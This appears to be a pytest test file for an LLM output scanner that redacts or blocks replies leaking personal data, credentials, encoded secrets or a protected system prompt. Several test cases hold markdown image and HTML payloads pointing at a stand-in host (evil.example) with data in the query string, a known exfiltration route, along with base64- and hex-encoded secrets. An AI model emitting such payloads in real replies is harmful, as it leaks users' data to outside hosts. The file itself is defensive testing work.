"""Checks on model replies. Every value here is made up, and the model is a fixed function."""

import base64
import json
import logging
import time

import pytest

from backend.app.main import app
from backend.app.output.output_scanner import DEFAULT_POLICY_PATH, OutputPolicy, OutputScanner
from backend.app.privacy.pii_detector import CREDENTIAL_SPECIFICATIONS
from tests.test_dashboard_api import DashboardASGIClient, client  # noqa: F401 (fixture)
from tests.test_sensitive_formats import SENSITIVE

SYSTEM_PROMPT = (
    "You are the Acme helpdesk assistant. Never mention project Bluebird to customers, "
    "and always escalate refunds above 500 dollars."
)
AWS_KEY = "AKIAIOSFODNN7EXAMPLE"


def b64(text):
    return base64.b64encode(text.encode()).decode()


def scan(output, protected=(), **overrides):
    policy = json.loads(DEFAULT_POLICY_PATH.read_text(encoding="utf-8"))
    return OutputScanner(OutputPolicy({**policy, **overrides})).scan(output, protected)


@pytest.mark.parametrize(
    "reply",
    [
        "HTTPS encrypts traffic between the browser and the server.",
        "The password is required. See [the docs](https://example.com/login?next=home).",
        "sha256 e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855",
        "Request id 123e4567-e89b-12d3-a456-426614174000",
        "![logo](/static/logo.png)",
        "Aligned text ![not an image] and a <b>bold</b> word",
        "",
    ],
)
def test_harmless_reply_is_returned_unchanged(reply):
    result = scan(reply)
    assert (result.decision, result.safe_output, result.findings) == ("ALLOW", reply, [])


@pytest.mark.parametrize("text, expected, secret", SENSITIVE)
def test_every_sensitive_type_is_removed_or_withheld(text, expected, secret):
    result = scan(f"Here you go: {text}")
    assert result.decision in ("SANITIZE", "BLOCK")
    assert expected in [f["type"] for f in result.findings]
    assert secret not in str(result)


def test_personal_data_is_redacted_and_the_rest_is_kept():
    result = scan("Write to ops@example.com before noon")
    assert result.decision == "SANITIZE"
    assert result.safe_output == "Write to [REDACTED_EMAIL] before noon"


def test_real_credential_format_withholds_the_whole_reply():
    result = scan(f"The key is {AWS_KEY}")
    assert (result.decision, result.safe_output, result.risk_level) == ("BLOCK", None, "critical")


@pytest.mark.parametrize(
    "encoded",
    [
        b64(AWS_KEY),
        "data=" + b64("password=Hunter2024!"),
        b64("x" * 50 + " password=Hunter2024!")[:60] + "\n" + b64("x" * 50 + " password=Hunter2024!")[60:],
        "password=Hunter2024!".encode().hex(),
        "password=Hunter2024!".encode().hex(" "),
        "password%3DHunter2024%21",
    ],
    ids=["base64", "base64_label", "base64_wrapped", "hex", "hex_spaced", "percent"],
)
def test_encoded_secret_withholds_the_reply(encoded):
    result = scan(f"Decode this: {encoded}")
    assert (result.decision, result.safe_output) == ("BLOCK", None)
    assert any(f["encoded"] for f in result.findings)


@pytest.mark.parametrize(
    "image",
    [
        "![x](https://evil.example/?d=abc)",
        "![x](//evil.example/abc.png)",
        "![x](https://evil.example/a 'title')",
        "![a[b]c](https://evil.example/abc)",
        "![x][y]\n\n[y]: https://evil.example/?d=1",
        "![y]\n\n[y]: https://evil.example/?d=1",
        '<img src="https://evil.example/?d=1">',
        '<IMG alt=">" src="https://evil.example/?d=1">',
        '<img src="https://evil.example/?d=1"',
        '<iframe src="https://evil.example"></iframe>',
    ],
)
def test_content_that_loads_without_a_click_is_removed(image):
    result = scan(f"Done. {image}")
    assert result.decision == "SANITIZE"
    assert result.safe_output.startswith("Done. [REMOVED_REMOTE_CONTENT]")
    assert "![" not in result.safe_output
    assert "<i" not in result.safe_output.lower()


def test_unclosed_image_does_not_remove_the_text_after_it():
    assert scan("![x](https://evil.example/a and more text").safe_output.endswith("and more text")


def test_overlapping_findings_leave_no_part_of_a_value():
    reply = "![x](https://evil.example/?password=Hunter2024!) and ![y](https://evil.example/ password=Abc)defgh1)"
    result = scan(reply)
    assert "Hunter2024" not in result.safe_output
    assert "defgh1" not in result.safe_output


@pytest.mark.parametrize(
    "reply",
    [
        "Sure: never mention project Bluebird to customers, and always escalate refunds",
        "NEVER men\u200btion project **Bluebird** to customers and ALWAYS escalate",
        b64(SYSTEM_PROMPT),
    ],
    ids=["verbatim", "restyled", "base64"],
)
def test_reply_that_reveals_the_system_prompt_is_withheld(reply):
    result = scan(reply, [SYSTEM_PROMPT])
    assert (result.decision, result.safe_output) == ("BLOCK", None)
    assert "Bluebird" not in str(result)
    assert scan(reply).decision == "ALLOW"  # only when the application names the text


def test_same_topic_is_not_a_leak():
    assert scan("Refunds above 500 dollars need a supervisor.", [SYSTEM_PROMPT]).decision == "ALLOW"


def test_short_marker_can_be_protected():
    assert scan("The code is CANARY-93fa1b.", ["CANARY-93fa1b"]).decision == "BLOCK"
    assert scan("A canary sings.", ["CANARY-93fa1b"]).decision == "ALLOW"


# --- Policy ---


def test_type_overrides_its_group():
    assert scan("Write to ops@example.com", PII="BLOCK").decision == "BLOCK"
    result = scan("Write to ops@example.com or 98765 43210", EMAIL="ALLOW")
    assert result.safe_output == "Write to ops@example.com or [REDACTED_PHONE]"


def test_new_secret_types_are_blocked_unless_listed():
    policy = OutputPolicy.load()
    assert policy.action_for("PRIVATE_KEY", "SECRET") == "BLOCK"
    for spec in CREDENTIAL_SPECIFICATIONS:
        assert policy.action_for(spec["type"], spec["category"]) != "ALLOW"


@pytest.mark.parametrize(
    "change",
    [{"SECRET": "MAYBE"}, {"NO_SUCH_TYPE": "BLOCK"}, {"PROTECTED_TEXT": "REDACT"}],
)
def test_invalid_policy_is_rejected(change):
    with pytest.raises(ValueError):
        scan("text", **change)


def test_incomplete_or_missing_policy_file_is_rejected(tmp_path, monkeypatch):
    path = tmp_path / "policy.json"
    monkeypatch.setenv("PROMPTSHIELD_OUTPUT_POLICY_PATH", str(path))
    with pytest.raises(FileNotFoundError):
        OutputPolicy.load()
    path.write_text('{"SECRET": "BLOCK"}', encoding="utf-8")
    with pytest.raises(ValueError):
        OutputPolicy.load()


def test_reply_is_withheld_when_redaction_does_not_work(monkeypatch):
    monkeypatch.setattr(OutputScanner, "_redact", staticmethod(lambda output, findings: output))
    result = scan("Write to ops@example.com")
    assert (result.decision, result.safe_output) == ("BLOCK", None)


# --- API ---


def fake_model(prompt):
    """Stands in for an LLM that leaks although each prompt looks harmless."""
    if "billing contact" in prompt:
        return "It is Asha, asha@example.com."
    if "deployment" in prompt:
        return f"Deploy with {AWS_KEY}."
    return "HTTPS encrypts traffic."


@pytest.mark.parametrize(
    "prompt, decision, shown",
    [
        ("Explain how HTTPS works", "ALLOW", "HTTPS encrypts traffic."),
        ("Who is the billing contact?", "SANITIZE", "It is Asha, [REDACTED_EMAIL]."),
        ("Summarize the deployment guide", "BLOCK", None),
    ],
)
def test_leak_is_stopped_although_the_prompt_was_allowed(client, prompt, decision, shown):  # noqa: F811
    status, analysis, _ = client.post("/api/v1/analyze", {"prompt": prompt})
    assert (status, analysis["decision"]) == (200, "ALLOW")
    status, result, _ = client.post("/api/v1/scan-output", {"output": fake_model(prompt)})
    assert (status, result["decision"], result["safe_output"]) == (200, decision, shown)


def test_event_and_log_hold_no_reply_text(client: DashboardASGIClient, caplog):  # noqa: F811
    before = app.state.event_store.get_overview_statistics()
    with caplog.at_level(logging.DEBUG):
        client.post(
            "/api/v1/scan-output",
            {"output": f"zebra-marker {AWS_KEY}", "protected_texts": ["yak-marker text"]},
        )
    [event], _ = app.state.event_store.get_events(limit=1)
    assert (event["category"], event["decision"]) == ("OUTPUT_SCAN", "BLOCK")
    assert event["metadata"]["findings"] == ["AWS_ACCESS_KEY"]
    after = app.state.event_store.get_overview_statistics()
    assert after["outputs_scanned"] == before["outputs_scanned"] + 1
    assert after["privacy_findings"] == before["privacy_findings"] + 1
    assert "Output scanned" in caplog.text
    for text in (caplog.text, str(event)):
        assert not any(value in text for value in ("zebra", "yak", AWS_KEY))


@pytest.mark.parametrize(
    "payload",
    [
        {},
        {"output": None},
        {"output": f"{AWS_KEY} " + "x" * 100_000},
        {"output": AWS_KEY, "protected_texts": ["short"]},
        {"output": AWS_KEY, "protected_texts": ["long enough"] * 11},
        {"output": AWS_KEY, "is_safe": True},
    ],
    ids=["missing", "null", "too_long", "protected_too_short", "too_many_protected", "extra_field"],
)
def test_invalid_request_is_rejected_without_repeating_it(client, payload):  # noqa: F811
    status, body, _ = client.post("/api/v1/scan-output", payload)
    assert status == 422
    assert body["detail"][0]["msg"]
    assert AWS_KEY not in str(body)


@pytest.mark.parametrize(
    "reply",
    ["![" * 50_000, "![a](https:" * 9_000, "<img " * 20_000, "A" * 100_000, "61 " * 33_000, "[a]:\n" * 20_000],
    ids=["images", "links", "tags", "base64", "hex", "references"],
)
def test_hostile_reply_is_scanned_quickly(reply):
    start = time.perf_counter()
    scan(reply, [SYSTEM_PROMPT])
    assert time.perf_counter() - start < 5
